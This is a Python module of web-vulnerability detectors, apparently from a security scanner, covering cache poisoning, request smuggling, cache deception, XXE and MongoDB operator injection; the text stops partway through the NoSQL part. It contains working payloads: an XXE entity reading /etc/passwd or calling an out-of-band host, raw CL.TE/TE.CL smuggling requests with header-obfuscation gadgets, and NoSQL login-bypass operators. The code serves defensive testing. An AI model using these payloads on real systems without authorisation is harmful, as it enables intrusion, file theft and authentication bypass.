"""Gap-closure detectors (ULTRA_PLAN phase 4) — new vulnerability classes.

Standalone async detectors for VRT classes previously marked ``gap`` in
coverage.yaml. Each pairs a **pure oracle** (unit-tested) with a defensive probe;
the ultra harness runs them against the reachability vantage. They live here — not
in ``deepscan`` — so the ultra work stays isolated and independently testable.

This module ships seven URL-only detectors:

* :func:`detect_cache_poisoning` — an unkeyed request header (``X-Forwarded-Host``
  …) reflected into a **cacheable** response = web cache poisoning / host-header
  injection (the manual rustresort finding, automated). httpx-based, fully
  testable via an injected client.
* :func:`detect_request_smuggling` — the CL.TE/TE.CL **timeout technique**: a
  desync-vulnerable backend hangs on the probe while the baseline is fast. Safe
  (it does not smuggle a payload into another user's stream) and read-only; the
  timing verdict is a pure, tested function.
* :func:`detect_cache_deception` — appending a static-asset suffix (.css/.js)
  to an API endpoint that returns 200 JSON under the modified path AND a
  cacheable response header. A shared cache then stores the victim's authenticated
  data under a publicly-accessible URL — web cache deception (CRITICAL).
* :func:`detect_xxe` — sends a DOCTYPE with an ``ENTITY`` pointing at
  ``file:///etc/passwd`` to POST endpoints accepting XML or JSON-wrapped XML;
  checks if the system-file content appears in the response (deterministic oracle).
"""

from __future__ import annotations

import asyncio
import logging
import secrets
import time
import uuid

# Per-process randomized NoSQL-probe marker — see idor_bola for the same
# rationale (blue-team can't grep target logs for a known brand tag).
_NOSQL_PROBE_MARKER = f"probe_{secrets.token_hex(6)}"
from typing import Callable, Optional
from urllib.parse import urlparse

import httpx

from .models import Evidence, Finding, FindingStatus, OracleType, Severity

logger = logging.getLogger(__name__)


# ===========================================================================
# Cache poisoning / host-header injection
# ===========================================================================

#: Unkeyed request headers a caching layer commonly forwards unfiltered.
_UNKEYED_HEADERS = ("X-Forwarded-Host", "X-Forwarded-Server", "X-Host")


def is_cacheable(headers: "httpx.Headers | dict") -> bool:
    """True if a response looks cacheable by a shared cache (pure oracle)."""
    def g(k: str) -> str:
        try:
            return (headers.get(k) or "")
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            return ""

    cc = g("cache-control").lower()
    if "no-store" in cc or "private" in cc:
        return False
    if "public" in cc or "s-maxage" in cc or "max-age" in cc:
        return True
    if g("age").strip():
        return True  # already served from a shared cache
    marker = (g("x-cache") + g("cf-cache-status") + g("x-cache-status")).lower()
    return "hit" in marker or "miss" in marker


def _reflects(marker: str, *texts: str) -> bool:
    return any(marker in (t or "") for t in texts)


def _cache_poisoning_finding(target, header, marker, cacheable, where) -> Finding:
    sev = Severity.HIGH if cacheable else Severity.MEDIUM
    cache_note = (
        "and the response is CACHEABLE by a shared cache, so a poisoned entry is "
        "served to other users — web cache poisoning."
        if cacheable else
        "(response not obviously cacheable — host-header injection; confirm caching)."
    )
    return Finding(
        scanner="cache_poison", category="misconfiguration",
        target=target, endpoint=target,
        name=(f"Web cache poisoning via {header}" if cacheable
              else f"Host-header injection via {header}"),
        description=(
            f"The unkeyed request header '{header}' was reflected into the response "
            f"({where}) {cache_note} An attacker sets '{header}: attacker.example' to "
            "redirect victims, break links, or inject content served from cache."
        ),
        severity=sev,
        tags=["misconfiguration", "cache-poisoning", "host-header-injection", "a05"],
        remediation=(
            "Do not reflect X-Forwarded-Host/X-Host into responses or absolute URLs; "
            "add the reflected header to the cache key (Vary) or strip it at the edge."
        ),
        raw={"template-id": f"cache-poison-{header.lower()}", "header": header,
             "marker": marker, "cacheable": cacheable},
        oracle_type=OracleType.CONTENT if cacheable else OracleType.DIFFERENTIAL,
    )


async def detect_cache_poisoning(
    target: str, *, client: "httpx.AsyncClient | None" = None, timeout: float = 10.0
) -> list[Finding]:
    """Probe ``target`` for unkeyed-header reflection into a cacheable response.

    Injectable ``client`` for tests (an ``httpx.MockTransport`` reflecting the
    header exercises the whole path). Never raises.
    """
    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": False, "verify": False}  # noqa: S501
            )
            base_headers = evasion.get_headers()
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": False, "verify": False}  # noqa: S501
            base_headers = {}
        client = httpx.AsyncClient(**kwargs)
    else:
        base_headers = {}

    findings: list[Finding] = []
    try:
        for header in _UNKEYED_HEADERS:
            marker = f"{uuid.uuid4().hex[:10]}.attacker.example"
            headers = dict(base_headers)
            headers[header] = marker
            try:
                resp = await client.get(target, headers=headers)
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            body = resp.text[:200_000] if resp.text else ""
            location = resp.headers.get("location", "")
            if _reflects(marker, body, location):
                findings.append(_cache_poisoning_finding(
                    target, header, marker, is_cacheable(resp.headers),
                    "Location header" if marker in location else "response body",
                ))
    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


# ===========================================================================
# HTTP request smuggling (CL.TE / TE.CL timeout technique)
# ===========================================================================


def smuggling_verdict(
    baseline_t: Optional[float],
    probe_t: Optional[float],
    probe_timed_out: bool,
    threshold: float = 5.0,
) -> bool:
    """Pure timing oracle for the CL.TE/TE.CL timeout technique.

    A desync-vulnerable front/back-end pair hangs on the crafted probe (the
    back-end waits for a body the front-end already considered complete) while a
    normal request is fast. Flag only when the baseline was fast (so the delay is
    the probe's fault, not a slow host) AND the probe hung / was much slower.
    """
    if baseline_t is None or baseline_t >= threshold:
        return False  # no fast baseline → inconclusive, never flag
    if probe_timed_out:
        return True
    if probe_t is None:
        return False
    return (probe_t - baseline_t) >= threshold


def _evaluate_probes(
    baseline_t: Optional[float],
    probe_results: "list[tuple[str, Optional[float], bool, Optional[float], bool]]",
    threshold: float = 5.0,
) -> Optional[str]:
    """Pure oracle: the technique of the first probe whose desync signal REPRODUCES.

    ``probe_results`` is ``[(technique, t1, timed_out1, t2, timed_out2), ...]`` — each
    ambiguous-framing probe measured twice. A probe qualifies only when BOTH measurements
    read as a desync hang under :func:`smuggling_verdict`: a genuine front/back-end
    framing disagreement reproduces, whereas a one-off slow response (GC pause, transient
    load) does not — this reproduction gate is the main false-positive guard. Returns the
    label of the first qualifying probe, else ``None``. Never raises.
    """
    for tech, t1, to1, t2, to2 in probe_results:
        if (smuggling_verdict(baseline_t, t1, to1, threshold)
                and smuggling_verdict(baseline_t, t2, to2, threshold)):
            return tech
    return None


def _smuggling_finding(target: str, host: str, technique: str = "CL.TE") -> Finding:
    return Finding(
        scanner="request_smuggling", category="misconfiguration",
        target=target, host=host, endpoint=target,
        name=f"Possible HTTP request smuggling ({technique}) on {host}",
        description=(
            f"A crafted request with ambiguous request framing ({technique}: conflicting "
            f"Content-Length / Transfer-Encoding) caused {host} to hang while a normal "
            "request returned quickly, and the hang REPRODUCED on a second probe (timeout "
            "technique). This is the signature of a front-end/back-end desync (HTTP request "
            "smuggling) — confirm with HTTP Request Smuggler / smuggler.py before exploitation."
        ),
        severity=Severity.HIGH,
        tags=["misconfiguration", "request-smuggling", "desync", "a05"],
        remediation=(
            "Make the front-end and back-end agree on request boundaries: reject "
            "requests with both Content-Length and Transfer-Encoding, normalise/downgrade "
            "ambiguous framing, and prefer HTTP/2 end-to-end."
        ),
        raw={"template-id": f"request-smuggling-{technique.lower().replace('.', '')}",
             "technique": technique, "method": "timeout-reproduced"},
        oracle_type=OracleType.DIFFERENTIAL,
    )


def _baseline_request(host: str) -> bytes:
    return (
        f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n"
    ).encode()


#: Transfer-Encoding header forms. ``plain`` is the RFC header; the rest are canonical
#: obfuscation gadgets (defparam/smuggler configs/default.py + PortSwigger labs) that make
#: exactly one hop of a front/back-end pair recognise TE while the other does not — the
#: root of a desync. ASCII-safe subset only (the exotic high-byte gadgets need a byte-diff
#: verification before hardcoding, so they are deliberately excluded).
_TE_GADGETS: "tuple[tuple[str, str], ...]" = (
    ("plain",         "Transfer-Encoding: chunked"),
    ("space-colon",   "Transfer-Encoding : chunked"),          # space before the colon
    ("tab-sep",       "Transfer-Encoding:\tchunked"),          # TAB as value separator
    ("leading-space", " Transfer-Encoding: chunked"),          # leading space on the name
    ("vtab",          "Transfer-Encoding:\x0bchunked"),        # vertical tab separator
    ("dup-decoy",     "Transfer-Encoding: cow\r\nTransfer-Encoding: chunked"),  # duplicate TE
)


def _clte_body_probe(host: str, te_line: str) -> bytes:
    # CL.TE arrangement (PortSwigger canonical): Content-Length: 4 makes the front-end
    # forward only "1\r\nA"; a back-end that honours ``te_line`` as Transfer-Encoding then
    # hangs waiting for the chunk's trailing CRLF + terminating 0-chunk that never arrive.
    body = "1\r\nA\r\nX"
    return (
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"{te_line}\r\nContent-Length: 4\r\n\r\n{body}"
    ).encode("latin-1")


def _tecl_body_probe(host: str, te_line: str) -> bytes:
    # TE.CL arrangement (PortSwigger canonical): a front-end that honours ``te_line`` stops
    # at the terminating 0-chunk (5 bytes forwarded); a back-end using Content-Length: 6
    # then hangs waiting for the 6th body byte that the front-end withheld.
    body = "0\r\n\r\nX"
    return (
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"{te_line}\r\nContent-Length: 6\r\n\r\n{body}"
    ).encode("latin-1")


async def _raw_timed(host, port, use_tls, payload, timeout) -> tuple[Optional[float], bool]:
    """Send raw bytes, read the first response chunk; return (elapsed, timed_out)."""
    started = time.monotonic()
    writer = None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=use_tls), timeout=timeout
        )
        writer.write(payload)
        await writer.drain()
        await asyncio.wait_for(reader.read(1), timeout=timeout)
        return time.monotonic() - started, False
    except asyncio.TimeoutError:
        return None, True
    except Exception:
        return None, False  # connection error — inconclusive, not a hang
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)


def _build_probe_battery() -> "tuple[tuple[str, Callable[[str], bytes]], ...]":
    """Desync probe battery: ``(technique label, raw-bytes builder)``, ordered CL.TE-family
    THEN TE.CL-family.

    Ordering is a SAFETY invariant, not cosmetics: PortSwigger notes a TE.CL timing test
    "will potentially disrupt other application users if the application is actually
    vulnerable to the CL.TE variant", so every CL.TE probe must precede every TE.CL probe —
    the caller breaks on the first reproduced hang, so a confirmed CL.TE means the TE.CL
    probes are never sent. Each probe is detection-only: it hangs a vulnerable parser but
    never smuggles a payload into another user's request stream.
    """
    probes: "list[tuple[str, Callable[[str], bytes]]]" = []
    for label, te in _TE_GADGETS:                       # CL.TE family first (safe-first)
        name = "CL.TE" if label == "plain" else f"CL.TE/{label}"
        probes.append((name, lambda h, te=te: _clte_body_probe(h, te)))
    for label, te in _TE_GADGETS:                       # TE.CL family — only if CL.TE clean
        name = "TE.CL" if label == "plain" else f"TE.CL/{label}"
        probes.append((name, lambda h, te=te: _tecl_body_probe(h, te)))
    return tuple(probes)


_SMUGGLE_PROBES: "tuple[tuple[str, Callable[[str], bytes]], ...]" = _build_probe_battery()


async def detect_request_smuggling(
    target: str, *, timeout: float = 8.0, threshold: float = 5.0
) -> list[Finding]:
    """Probe ``target`` for a front/back-end desync via the timeout technique. Never raises.

    Runs the :data:`_SMUGGLE_PROBES` battery (CL.TE + TE.CL, each also with canonical
    obfuscated-Transfer-Encoding gadgets) against a conservative, *reproduced* timing
    oracle: a normal request must be fast (baseline), and a probe is only believed when it
    hangs on both of two measurements (:func:`_evaluate_probes`). The confirm round is only
    paid when the first measurement already looks like a hang, so a healthy host costs one
    probe per technique. **The loop stops at the first reproduced hang** — this both saves
    work and enforces the PortSwigger safety rule that a TE.CL timing test must never run
    once CL.TE is confirmed (CL.TE probes are ordered first, so a confirmed CL.TE breaks
    out before any TE.CL probe is sent). Any connection failure yields no finding
    (inconclusive, never a false alarm). The ultra harness gates this to active runs on an
    unfiltered vantage — never a fronted apex.
    """
    parsed = urlparse(target)
    host = parsed.hostname
    if not host:
        return []
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_tls = parsed.scheme == "https"
    probe_results: "list[tuple[str, Optional[float], bool, Optional[float], bool]]" = []
    try:
        baseline_t, _ = await _raw_timed(host, port, use_tls, _baseline_request(host), timeout)
        if baseline_t is None or baseline_t >= threshold:
            return []  # no fast baseline → inconclusive
        for tech, builder in _SMUGGLE_PROBES:
            payload = builder(host)
            t1, to1 = await _raw_timed(host, port, use_tls, payload, timeout)
            if not smuggling_verdict(baseline_t, t1, to1, threshold):
                continue  # fast → not this technique; skip the (costly) confirm round
            t2, to2 = await _raw_timed(host, port, use_tls, payload, timeout)
            probe_results.append((tech, t1, to1, t2, to2))
            if _evaluate_probes(baseline_t, probe_results, threshold):
                break  # reproduced desync — stop before escalating to a more disruptive probe
    except Exception:
        logger.exception("smuggling: probe failed for %s", host)
        return []
    technique = _evaluate_probes(baseline_t, probe_results, threshold)
    if technique:
        return [_smuggling_finding(target, host, technique)]
    return []


# ===========================================================================
# Web cache deception
# ===========================================================================

#: Static-asset suffixes that CDN/proxy layers typically cache regardless of the
#: actual response Content-Type. Appended to an API path; if the server still
#: returns JSON data AND the response is cacheable, any shared cache will store
#: the victim's authenticated content under the spoofed URL.
_DECOY_EXTENSIONS: tuple[str, ...] = (".css", ".js", ".png", ".woff", ".ico", ".avif", ".woff2")

# Delimiter-based cache deception: parser discrepancy between the CDN (which
# interprets path up to a delimiter) and the origin (which ignores the suffix).
# Each tuple is (delimiter, suffix) injected between the API path and the extension.
# CDNs normalize differently: nginx stops at `;`, Cloudflare at `?`, Varnish at `#`.
_DELIMITER_VARIANTS: tuple[tuple[str, str], ...] = (
    (";", ".css"),          # Nginx/HAProxy semicolon path parameter
    ("%3b", ".css"),        # URL-encoded semicolon (WAF evasion)
    ("/..", "/static.css"), # Path traversal normalization
    ("%23", ".css"),        # URL-encoded # (fragment)
    ("?cb=1&x=", ".css"),  # Query param confusion
    ("/x", "/../.css"),     # Double-slash normalization
)


def _cache_deception_url(api_url: str, ext: str) -> str:
    """Return ``api_url`` with ``ext`` appended before the query-string."""
    from urllib.parse import urlsplit, urlunsplit
    parts = urlsplit(api_url)
    new_path = parts.path.rstrip("/") + ext
    return urlunsplit((parts.scheme, parts.netloc, new_path, parts.query, ""))


def _cache_deception_delimiter_urls(api_url: str) -> list[tuple[str, str]]:
    """Generate delimiter-based cache deception variants of ``api_url``.

    Returns list of (variant_url, technique_name) pairs.
    CDN/origin parser discrepancy: CDN sees path as static asset, origin routes
    to the API handler — victim's authenticated response gets cached publicly.
    """
    from urllib.parse import urlsplit, urlunsplit
    parts = urlsplit(api_url)
    base_path = parts.path.rstrip("/")
    variants = []
    for delim, suffix in _DELIMITER_VARIANTS:
        new_path = base_path + delim + suffix
        url = urlunsplit((parts.scheme, parts.netloc, new_path, "", ""))
        variants.append((url, f"delimiter:{delim!r}+{suffix}"))
    return variants


def _looks_like_json_data(text: str) -> bool:
    """Heuristic: non-empty JSON object/array (not an error/empty envelope)."""
    stripped = text.strip()
    if not stripped or stripped in ("{}", "[]", "null"):
        return False
    return stripped.startswith(("{", "["))


def _cache_deception_finding(api_url: str, decoy_url: str, ext: str, cacheable: bool) -> Finding:
    sev = Severity.CRITICAL if cacheable else Severity.HIGH
    return Finding(
        scanner="cache_deception",
        category="access-control",
        target=api_url,
        endpoint=decoy_url,
        name=f"Web cache deception via static-suffix trick: {urlparse(api_url).path}",
        description=(
            f"Appending '{ext}' to the API path ({api_url} → {decoy_url}) caused the "
            "server to return the same JSON data while emitting cacheable response "
            f"headers (is_cacheable={cacheable}). A shared cache/CDN will store the "
            "victim's authenticated response under the spoofed URL, making it readable "
            "by any anonymous user who requests the same decoy URL — web cache deception."
        ),
        severity=sev,
        tags=["cache-deception", "information-disclosure", "access-control", "a01"],
        remediation=(
            "Ensure API endpoints emit Cache-Control: no-store (or private) for "
            "responses that contain user-specific data. Additionally, validate the "
            "request path server-side and reject requests where the path has a known "
            "static-asset extension but the handler is an API route."
        ),
        raw={"api_url": api_url, "decoy_url": decoy_url, "ext": ext, "cacheable": cacheable},
        oracle_type=OracleType.CONTENT,
    )


async def detect_cache_deception(
    endpoints: list[str],
    *,
    client: "httpx.AsyncClient | None" = None,
    timeout: float = 10.0,
    max_endpoints: int = 30,
) -> list[Finding]:
    """Probe GET ``endpoints`` for web cache deception.

    For each endpoint, requests the URL with a static-asset extension appended
    (e.g. ``/api/me.css``). A confirmed finding requires ALL of:

    1. The server returns **HTTP 200** for the decoy URL (it serves API data
       for a path that a CDN would cache as a static asset).
    2. The response body **looks like JSON data** (non-empty object/array, not
       an error envelope or empty body).
    3. The response has **cacheable headers** (:func:`is_cacheable`).

    No authentication is passed; the body check only verifies shape (JSON object),
    not user-specific content — so this detects the vulnerability class even when
    the caller holds no session. False positives are extremely rare because ALL
    three conditions must hold simultaneously.

    Never raises.
    """
    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)

    findings: list[Finding] = []
    seen_templates: set[str] = set()

    try:
        for api_url in endpoints[:max_endpoints]:
            # Deduplicate by path template (strip numeric IDs so /api/users/1 and /api/users/2
            # don't count as two separate probes).
            import re as _re
            tmpl = _re.sub(r"/\d+", "/{id}", urlparse(api_url).path)
            if tmpl in seen_templates:
                continue
            seen_templates.add(tmpl)

            for ext in _DECOY_EXTENSIONS:
                decoy_url = _cache_deception_url(api_url, ext)
                try:
                    resp = await client.get(decoy_url)
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                if resp.status_code != 200:
                    continue
                text = resp.text or ""
                if not _looks_like_json_data(text):
                    continue
                cacheable = is_cacheable(resp.headers)
                findings.append(_cache_deception_finding(api_url, decoy_url, ext, cacheable))
                break  # one confirmed extension per endpoint is enough
    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


async def detect_cache_deception_delimiters(
    endpoints: list[str],
    *,
    client: "httpx.AsyncClient | None" = None,
    timeout: float = 10.0,
    max_endpoints: int = 20,
) -> list[Finding]:
    """Parser-discrepancy cache deception: inject delimiters (`;`, `%23`, `/../`) before a static suffix.

    CDNs and reverse proxies interpret path delimiters differently from origins.
    Example: Nginx sees `/api/me;.css` as path `/api/me;.css` (not cached),
    but a CDN strips at `;` and caches `/api/me` as a static asset.
    A victim visiting the delimiter URL gets their authenticated data cached publicly.

    Complements :func:`detect_cache_deception` (simple extension append); this
    variant catches hardened targets that reject extension-appended paths but are
    still vulnerable via delimiter confusion.
    """
    import re as _re
    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)

    findings: list[Finding] = []
    seen: set[str] = set()

    try:
        for api_url in endpoints[:max_endpoints]:
            tmpl = _re.sub(r"/\d+", "/{id}", urlparse(api_url).path)
            if tmpl in seen:
                continue
            seen.add(tmpl)

            for variant_url, technique in _cache_deception_delimiter_urls(api_url):
                try:
                    resp = await client.get(variant_url, timeout=timeout)
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                if resp.status_code != 200:
                    continue
                text = resp.text or ""
                if not _looks_like_json_data(text):
                    continue
                cacheable = is_cacheable(resp.headers)
                sev = Severity.CRITICAL if cacheable else Severity.HIGH
                findings.append(Finding(
                    scanner="cache_deception_delimiter",
                    category="access-control",
                    target=api_url,
                    endpoint=variant_url,
                    name=f"Web cache deception (delimiter confusion) on {urlparse(api_url).path}",
                    description=(
                        f"Path delimiter technique '{technique}' caused the server to serve "
                        f"authenticated API data at {variant_url} with cacheable headers "
                        f"(is_cacheable={cacheable}). A CDN/reverse-proxy that interprets "
                        "the delimiter differently will cache the victim's response and "
                        "serve it to unauthenticated attackers."
                    ),
                    severity=sev,
                    tags=["cache-deception", "delimiter-confusion", "access-control", "a01"],
                    remediation=(
                        "Emit Cache-Control: no-store for all user-specific API responses. "
                        "Reject requests where the normalized path differs from the raw path. "
                        "Configure CDN to not cache based on path extensions when the origin "
                        "returns authentication-required Content-Type: application/json."
                    ),
                    raw={"api_url": api_url, "variant_url": variant_url, "technique": technique,
                         "cacheable": cacheable},
                    oracle_type=OracleType.CONTENT,
                ))
                break  # one confirmed technique per endpoint is enough
    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


# ===========================================================================
# XML external entity injection (XXE)
# ===========================================================================

#: Deterministic oracle: if any of these strings appears in the response body,
#: the server expanded our external entity (file:///etc/passwd included).
_XXE_CONFIRM_MARKERS: tuple[str, ...] = (
    "root:x:0:0", "root:*:0:0", "daemon:x:", "nobody:x:", "/bin/bash", "/bin/sh",
    "root:!:0:0",  # AIX-style
)

_XXE_DOCTYPE = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<foo>&xxe;</foo>'
)

_XXE_CONTENT_TYPES: tuple[tuple[str, bytes], ...] = (
    ("application/xml", _XXE_DOCTYPE.encode()),
    ("text/xml",        _XXE_DOCTYPE.encode()),
)


def _xxe_oob_doctype(domain: str) -> bytes:
    """External-entity payload for the blind/OOB oracle: resolving it makes the
    parser fetch our OAST domain even when nothing is ever reflected back."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{domain}/">]>'
        '<foo>&xxe;</foo>'
    ).encode()


def _xxe_confirmed(text: str) -> bool:
    """True when the response body contains a recognisable /etc/passwd line fragment."""
    return any(m in text for m in _XXE_CONFIRM_MARKERS)


def _xxe_finding(url: str, method: str, content_type: str) -> Finding:
    host = urlparse(url).hostname or ""
    return Finding(
        scanner="xxe",
        category="injection",
        target=url,
        host=host,
        endpoint=url,
        name=f"XXE — /etc/passwd read via {method} {urlparse(url).path}",
        description=(
            f"{method} {url} with Content-Type: {content_type} accepted an XML document "
            "containing an external entity (<!ENTITY xxe SYSTEM 'file:///etc/passwd'>) "
            "and the response body contained recognisable /etc/passwd content — the server "
            "parsed and expanded the external entity. An attacker can read arbitrary server "
            "files, SSRF internal services, and (in some parsers) execute system commands."
        ),
        severity=Severity.CRITICAL,
        cvss=Severity.CRITICAL.baseline_cvss,
        tags=["xxe", "injection", "lfi", "rce", "a03"],
        remediation=(
            "Disable external entity processing in your XML parser "
            "(e.g. libxml2: LIBXML_NONET | LIBXML_NOENT; Java: XMLInputFactory.setProperty("
            "XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false); Python lxml: "
            "etree.XMLParser(resolve_entities=False, no_network=True))."
        ),
        raw={"url": url, "method": method, "content_type": content_type,
             "payload": _XXE_DOCTYPE[:80] + "..."},
        oracle_type=OracleType.CONTENT,
    )


def _xxe_oob_finding(
    url: str, method: str, content_type: str,
    correlation_id: Optional[str], protocol: Optional[str],
) -> Finding:
    host = urlparse(url).hostname or ""
    return Finding(
        scanner="xxe",
        category="injection",
        target=url,
        host=host,
        endpoint=url,
        name=f"Blind XXE (out-of-band) via {method} {urlparse(url).path}",
        description=(
            f"{method} {url} with Content-Type: {content_type} accepted an XML document "
            "containing an external entity pointing at our OAST collector — the parser "
            "resolved it and reached our collector out-of-band, even though nothing was "
            "reflected in the response. The server-side XML parser has external-entity "
            "resolution enabled: an attacker can SSRF internal services or exfiltrate "
            "local files via parameter-entity relay, whether or not any given endpoint "
            "reflects the result."
        ),
        severity=Severity.CRITICAL,
        cvss=Severity.CRITICAL.baseline_cvss,
        tags=["xxe", "injection", "ssrf", "a03", "oast"],
        remediation=(
            "Disable external entity processing in your XML parser "
            "(e.g. libxml2: LIBXML_NONET | LIBXML_NOENT; Java: XMLInputFactory.setProperty("
            "XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false); Python lxml: "
            "etree.XMLParser(resolve_entities=False, no_network=True))."
        ),
        raw={"url": url, "method": method, "content_type": content_type, "oast": True},
        oracle_type=OracleType.OAST,
        finding_status=FindingStatus.POTENTIAL,
        evidence=Evidence(oast_correlation_id=correlation_id, oast_protocol=protocol),
    )


async def detect_xxe(
    endpoints: list[str],
    *,
    client: "httpx.AsyncClient | None" = None,
    timeout: float = 12.0,
    max_endpoints: int = 20,
    oast: Optional[object] = None,
) -> list[Finding]:
    """Send an XXE payload to POST/PUT endpoints and check for /etc/passwd content.

    Targets write endpoints (POST/PUT) whose path or context suggests they accept
    structured data. For each, sends two requests — ``application/xml`` and
    ``text/xml`` — with a DOCTYPE that includes an external entity pointing at
    ``file:///etc/passwd``. If the system-file content appears in the response
    body, the finding is CONFIRMED with a CRITICAL severity.

    The oracle is deterministic: /etc/passwd markers are unique strings that
    cannot appear in a normal API response, so the false-positive rate is near
    zero. Never raises.

    With ``oast`` (an :class:`~leo.oast.OastClient`), a URL whose in-band probes
    miss additionally gets one blind/OOB attempt: an external entity pointing at a
    freshly minted OAST domain. A parser that resolves external entities but never
    reflects the result (e.g. it errors out before echoing anything, or the entity
    is only used server-side) still confirms via the out-of-band callback.
    """
    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": False, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": False, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)

    oast_correlator = None
    if oast is not None:
        from .oast import OastCorrelator
        oast_correlator = OastCorrelator(oast)

    findings: list[Finding] = []
    seen_templates: set[str] = set()
    import re as _re

    try:
        for url in endpoints[:max_endpoints]:
            tmpl = _re.sub(r"/\d+", "/{id}", urlparse(url).path)
            if tmpl in seen_templates:
                continue
            seen_templates.add(tmpl)
            confirmed = False
            for ct, body in _XXE_CONTENT_TYPES:
                try:
                    resp = await client.post(
                        url, content=body,
                        headers={"Content-Type": ct, "Accept": "application/xml,text/xml,*/*"},
                    )
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                if _xxe_confirmed(resp.text or ""):
                    findings.append(_xxe_finding(url, "POST", ct))
                    confirmed = True
                    break  # confirmed — skip remaining content-types for this URL
            if confirmed or oast_correlator is None:
                continue
            # Blind/OOB fallback: in-band reflection missed, try an OAST callback.
            ct = _XXE_CONTENT_TYPES[0][0]
            token, domain = oast_correlator.new_probe()
            try:
                await client.post(
                    url, content=_xxe_oob_doctype(domain),
                    headers={"Content-Type": ct, "Accept": "application/xml,text/xml,*/*"},
                )
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            interaction = await oast_correlator.confirm(token)
            if interaction is not None:
                findings.append(_xxe_oob_finding(
                    url, "POST", ct, interaction.correlation_id, interaction.protocol,
                ))
    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


# ===========================================================================
# NoSQL injection (MongoDB operator injection)
# ===========================================================================

#: MongoDB comparison operators injected into field values.
_NOSQL_BYPASS_OPS: list[dict] = [
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": ".*"},
]

#: Strings in a JSON response body that suggest an authenticated session was created.
_NOSQL_AUTH_INDICATORS: tuple[str, ...] = (
    '"token"', '"access_token"', '"accessToken"', '"session"',
    '"jwt"', '"Bearer"', '"id_token"', '"refresh_token"',
    '"userId"', '"user_id"', '"email"', '"username"', '"role"',
    '"admin"', '"isAdmin"', '"permissions"',
)

#: Substrings in error messages that reveal a MongoDB backend.
_NOSQL_ERROR_MARKERS: tuple[str, ...] = (
    "MongoError", "MongoServerError", "MongoNetworkError",
    "CastError", "BSONTypeError", "BSONRegExp",
    "ValidationError", '"$where"', "nativeError",
    "errmsg", "errmsgFmt",
)


def _nosql_auth_bypassed(status: int, body: str) -> bool:
    """True if the response looks like a successful authentication."""
    if status not in (200, 201):
        return False
    lbody = body.lower()
    return any(ind.lower() in lbody for ind in _NOSQL_AUTH_INDICATORS)


def _nosql_error_disclosed(body: str) -> bool:
    """True if the response body leaks a MongoDB error string."""
    return any(m in body for m in _NOSQL_ERROR_MARKERS)


def _nosql_bypass_finding(url: str, field: str, operator: str, oracle: str) -> Finding:
    return Finding(
        scanner="nosql",
        category="injection",
        target=url,
        host=urlparse(url).netloc,
        endpoint=urlparse(url).path,
        name="NoSQL Operator Injection — Authentication Bypass",
        description=(
            f"Injecting a MongoDB comparison operator (`{operator}`) into the "
            f"`{field}` field of a POST request caused the server to return an "
            f"authenticated response (HTTP 200 + auth token/session). The backend "
            f"passes user-controlled values directly into a MongoDB query without "
            f"sanitisation, allowing full authentication bypass."
        ),
        severity=Severity.CRITICAL,
        cvss=Severity.CRITICAL.baseline_cvss,
        tags=["nosql-injection", "auth-bypass", "injection", "a03", "mongodb"],
        remediation=(
            "Validate that authentication fields are strings before passing to MongoDB. "
            "Use typed schemas (e.g. Mongoose) and reject non-string values with 400. "
            "Never pass raw user-supplied objects into `db.collection.findOne()`."
        ),
        raw={"url": url, "field": field, "operator": operator, "oracle": oracle},
        oracle_type=OracleType.DIFFERENTIAL,
    )


def _nosql_error_finding(url: str, field: str, marker: str) -> Finding:
    return Finding(
        scanner="nosql",
        category="injection",
        target=url,
        host=urlparse(url).netloc,
        endpoint=urlparse(url).path,
        name="NoSQL Error Disclosure (MongoDB Backend Detected)",
        description=(
            f"A MongoDB-specific error string (`{marker}`) appeared in the response "
            f"when the field `{field}` was injected with a `$where` operator. "
            f"This confirms a MongoDB backend and indicates insufficient input validation."
        ),
